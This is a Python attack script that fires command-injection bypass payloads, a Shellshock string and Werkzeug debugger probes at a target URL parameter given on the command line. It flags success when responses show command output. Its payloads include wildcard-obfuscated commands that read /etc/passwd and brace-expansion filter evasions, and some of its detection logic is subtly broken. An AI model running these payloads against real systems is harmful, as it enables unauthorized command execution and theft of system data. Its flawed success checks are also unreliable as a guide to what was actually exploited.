#!/usr/bin/env python3
"""
rce_advanced_test.py

Advanced RCE Testing Module
Tests various RCE bypass techniques

Includes:
- Werkzeug debugger detection
- Command injection bypasses
- Shellshock testing
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# RCE bypass payloads
RCE_BYPASS_PAYLOADS = {
    'werkzeug_debug': [
        'strіng',  # Cyrillic 'і' instead of 'i'
    ],
    'basic_bypass': [
        "i'''d",
        'i"""d',
        '\\l\\s -l\\a\\h',
        'cat /e?c/p?ss??',
        'cat /e??/??ss*',
        '{ls,}',
        '{ls,-a}',
    ],
    'shellshock': [
        '() { :;}; echo vulnerable',
    ],
}

def test_werkzeug_debugger(base_url, session):
    """Test for Werkzeug debugger exposure."""
    result = {
        'debugger_detected': False,
        'pin_required': False,
        'error': None
    }
    
    # Common Werkzeug debugger paths
    debug_paths = [
        '/console',
        '/debug',
        '/_debug',
    ]
    
    for path in debug_paths:
        try:
            test_url = urljoin(base_url, path)
            resp = session.get(test_url, timeout=5, verify=False)
            
            # Check for Werkzeug console indicators
            if 'Werkzeug' in resp.text and 'console' in resp.text.lower():
                result['debugger_detected'] = True
                if 'PIN' in resp.text or 'pin' in resp.text.lower():
                    result['pin_required'] = True
                break
        except:
            pass
    
    return result

def test_rce_bypass(endpoint_url, param_name, payload, session):
    """Test RCE bypass with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'category': None,
        'status_code': None,
        'command_executed': False,
        'bypass_successful': False,
        'error': None
    }
    
    # Determine category
    if 'werkzeug' in payload.lower():
        result['category'] = 'werkzeug_debug'
    elif any(char in payload for char in ['{', '}', '?', '*']):
        result['category'] = 'wildcard_bypass'
    elif '()' in payload:
        result['category'] = 'shellshock'
    else:
        result['category'] = 'basic_bypass'
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        
        # Check for command execution indicators
        # 1. Command output patterns
        output_patterns = [
            r'uid=\d+',
            r'gid=\d+',
            r'/bin/',
            r'/usr/',
            r'root:',
        ]
        
        for pattern in output_patterns:
            if re.search(pattern, resp.text):
                result['command_executed'] = True
                result['bypass_successful'] = True
                break
        
        # 2. Shellshock indicators
        if 'vulnerable' in resp.text.lower() and '()' in payload:
            result['command_executed'] = True
            result['bypass_successful'] = True
        
        # 3. Error messages indicating command attempt
        error_indicators = ['command not found', 'permission denied', 'cannot execute']
        if any(indicator in resp.text.lower() for indicator in error_indicators):
            result['bypass_successful'] = True  # Bypass attempted
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 rce_advanced_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 rce_advanced_test.py http://target.com /exec cmd")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else base_url
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'cmd'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"rce_advanced_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Advanced RCE Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing RCE bypass techniques")
    print("    Includes: Werkzeug debugger, command bypasses, Shellshock")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': '() { :; }; /bin/echo',  # Shellshock test in User-Agent
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test Werkzeug debugger
    print("[*] Testing for Werkzeug debugger...")
    werkzeug_result = test_werkzeug_debugger(base_url, session)
    if werkzeug_result.get('debugger_detected'):
        print("  [CRITICAL] Werkzeug debugger detected!")
        if werkzeug_result.get('pin_required'):
            print("      PIN protection enabled")
        all_results.append({
            'type': 'werkzeug_debugger',
            'result': werkzeug_result
        })
    
    # Test RCE bypasses
    print("\n[*] Testing RCE bypass techniques...")
    for category, payloads in RCE_BYPASS_PAYLOADS.items():
        print(f"  → {category}...")
        for payload in payloads[:2]:  # Limit to 2 per category
            result = test_rce_bypass(full_endpoint, param_name, payload, session)
            all_results.append(result)
            
            if result.get('command_executed'):
                print(f"    [CRITICAL] {category}: Command execution detected!")
            elif result.get('bypass_successful'):
                print(f"    [✓] {category}: Bypass technique successful")
    
    # Save results
    summary_path = os.path.join(results_dir, 'rce_advanced_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'command_executions': len([r for r in all_results if r.get('command_executed')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  Command executions: {len([r for r in all_results if r.get('command_executed')])}")

if __name__ == "__main__":
    main()



